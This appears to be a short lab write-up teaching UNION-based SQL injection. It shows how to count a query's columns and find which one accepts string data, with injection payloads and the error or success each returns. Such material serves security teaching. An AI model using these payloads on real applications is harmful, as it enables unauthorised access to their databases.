## Identifying Data Types

Once we know the number of columns, we can test which columns accept string data types by using a series of `UNION SELECT` statements with text values positioned in each column.

**Examples:**
```sql
' UNION SELECT 'a',NULL,NULL,NULL--
' UNION SELECT NULL,'a',NULL,NULL--
' UNION SELECT NULL,NULL,'a',NULL--
' UNION SELECT NULL,NULL,NULL,'a'--
```

Columns incompatible with the string type will return a database error:
```
Conversion failed when converting the varchar value 'a' to data type int.
```

## Laboratory

**Objective:** Identify which column returns string data type (e.g., 'u3b8Fc').

**Procedure:**

1. Determine the number of columns:
   ```sql
   ' UNION SELECT NULL--               → Database error
   ' UNION SELECT NULL,NULL--          → Database error
   ' UNION SELECT NULL,NULL,NULL--     → Status 200 (success)
   ```

2. Test the data type of each column:
   ```sql
   ' UNION SELECT 'a',NULL,NULL--      → Database error (1st column is not string)
   ' UNION SELECT NULL,'a',NULL--      → Status 200 (success - 2nd column is string)
   ' UNION SELECT NULL,'a','a'--       → Database error (3rd column is not string)
   ```

**Conclusion:** The second column accepts strings; the others do not.